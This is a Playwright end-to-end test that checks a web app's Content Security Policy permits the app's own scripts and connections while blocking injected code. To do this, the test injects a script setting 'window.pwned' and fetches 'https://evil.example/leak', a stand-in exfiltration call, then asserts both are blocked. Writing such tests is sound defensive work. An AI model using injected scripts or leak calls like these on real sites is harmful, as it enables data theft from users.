import { expect, test } from '@playwright/test'

/** Production build only (`bun run test:e2e:prod`): the policy is added at build. */
test('the CSP blocks injected script but nothing the app itself does', async ({
  page,
}) => {
  await page.addInitScript(() => {
    const seen: string[] = []
    Object.assign(window, { cspViolations: seen })
    document.addEventListener('securitypolicyviolation', (event) => {
      seen.push(`${event.effectiveDirective} ${event.blockedURI}`)
    })
  })
  const violations = () =>
    page.evaluate(
      () => (window as unknown as { cspViolations: string[] }).cspViolations,
    )

  // Theme script, app bundle, service worker, relay socket and QR image.
  await page.goto('/')
  await page.getByTestId('file-input').setInputFiles({
    name: 'a.txt',
    mimeType: 'text/plain',
    buffer: Buffer.from('hello'),
  })
  await page.getByTestId('send-files').click()
  await expect(page.getByTestId('pairing-link')).toBeVisible()
  expect(await violations()).toEqual([])

  await page.evaluate(() => {
    const script = document.createElement('script')
    script.textContent = 'window.pwned = true'
    document.head.append(script)
    return fetch('https://evil.example/leak').catch(() => {})
  })
  expect(await page.evaluate(() => 'pwned' in window)).toBe(false)
  expect((await violations()).map((v) => v.split(' ')[0])).toEqual([
    'script-src-elem',
    'connect-src',
  ])
})
